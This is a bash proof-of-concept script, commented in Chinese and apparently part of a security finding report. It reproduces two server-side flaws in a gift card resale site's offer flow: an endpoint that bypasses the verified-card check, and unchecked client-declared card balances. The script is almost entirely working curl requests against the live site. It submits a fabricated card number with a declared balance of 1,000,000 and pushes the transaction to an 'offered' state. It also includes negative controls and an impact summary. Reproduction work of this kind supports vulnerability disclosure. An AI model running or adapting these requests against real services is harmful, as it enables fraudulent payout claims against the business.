#!/usr/bin/env bash
# cardcookie.com 卖家报价链两处服务端信任缺陷（task#18 / finding 81 实测复现）
# ① final-offer 绕过账号级「已验证信用卡」门（该门只覆盖 /api/v1/acquire/submit-all）
# ② enter-gift-card 对客户端申报的 reported_balance / reported_reclaim_value 不校验、不钳制、不校验符号
# 结论：用不存在的测试 PAN 即可生成任意金额报价单（offered），变现仍卡人工审核 + ACH

set -u
T=https://cardcookie.com
UA="${ARTEX_UA:-Mozilla/5.0}"
SID="${SID:?需要自控账号的 _CARDCOOKIE_session 会话值}"
BRAND_ID="${BRAND_ID:-576}"        # LOFT=576（:max_balance 50000 / :min_balance 1000）
PAN="${PAN:-4444333322221111}"     # 自造测试卡号，不对应任何真实卡
PIN="${PIN:-9999}"
BAL="${BAL:-1000000}"              # 申报余额（原样落库；可试 50000 / 0 / -5000）
RECLAIM="${RECLAIM:-600000}"       # 申报回收值

C="curl -sS --noproxy '*' -A $UA -b CARDCOOKIE_session=$SID"

# ---------- 步骤一：建 direct-txn 并申报超额余额 ----------
$C -i -X POST "$T/sell-gift-cards/enter-gift-card" \
  --data-urlencode "action=[:acquire/new-txn {:reported-cards [{:number \"$PAN\", :pin \"$PIN\", :pin/height 40, :pin/parent-width 330, :reported_reclaim_value $RECLAIM, :reported_balance $BAL, :id 1, :number/height 40, :brand_id $BRAND_ID, :number/parent-width 330}]}]" \
  -o eg.hdr -D eg.hdr.d
cat eg.hdr.d
# 期望：302 → /sell-gift-cards/login-redirect
# 若 302 到 /sell-gift-cards（无 login-redirect）→ :number/:pin 为空串，未建单

# ---------- 步骤二：读落库值与账号状态 ----------
$C -L "$T/sell-gift-cards/payment" -o pay.html
grep -o '"~:reported_[a-z_]*",[-0-9]*' pay.html          # 期望原样 1000000 / 600000
grep -o '"~:credit-cards",\[[^]]*\]' pay.html            # 期望 []（无已验证信用卡）
grep -o '"~:bank-account",[^,]*' pay.html                # 期望 null
TXN=$(grep -oE 'b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}' pay.html | head -1)
echo "TXN=$TXN"
# 换值复测钳制：BAL=50000 RECLAIM=30000 / BAL=0 / BAL=-5000 各跑一遍步骤一~二，值原样落库即坐实无校验

# ---------- 步骤三：走 final-offer 绕过 cc 门 ----------
$C -i -X POST "$T/sell-gift-cards/final-offer" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "txn-id=$TXN&accept=true"
# 期望：HTTP/2 302 → /sell-gift-cards/confirmation?txn-id=$TXN

# ---------- 步骤四：确认状态机推进 ----------
$C "$T/sell-gift-cards/confirmation?txn-id=$TXN" -o confirm.html
grep -o '"~:state","[a-z]*"' confirm.html                # 期望 "offered"
grep -o '"~:accepted_ts",[^,]*' confirm.html             # 期望 null
grep -oE '<BRAND> \$[0-9,.]* \*\*\*\*[0-9]{4} \$[0-9,.]*' confirm.html
grep -o 'Offer placed successfully' confirm.html

# ---------- 步骤五：关键对照（cc 门只覆盖 submit-all）----------
$C -X POST "$T/api/v1/acquire/submit-all" \
  -H 'Content-Type: application/edn' \
  --data "{:payload {:txn {:id #uuid $TXN :reported_reclaim_value $RECLAIM}}}"
echo
# 期望：200 {:error :cc/not-found} —— 同账号同 txn，两条路径服务端校验不一致

# ---------- 阴性对照 ----------
# accept=1     → 200 "Unexpected error | Cardcookie"（不做 truthy 强转）
# accept=false → 302 /sell-gift-cards 且 txn :state=trashed
# 随机 txn-id+accept=true → 302 /sell-gift-cards（与 false 同形，无存在性 oracle）
# 无 Cookie    → 302 /signin?redirect=/sell-gift-cards/final-offer

# ---------- 影响边界 ----------
# offered 后 1 分钟仍为 offered：accepted_ts / paid_ts / transfer_amount 全 null，
# 页面明示 "Our team will now review your order"；payout 仅 ACH，update-bank 需 Stripe Connected Account。
# 即：可凭空制造任意金额虚假报价，变现依赖人工审核 + 银行账户两步。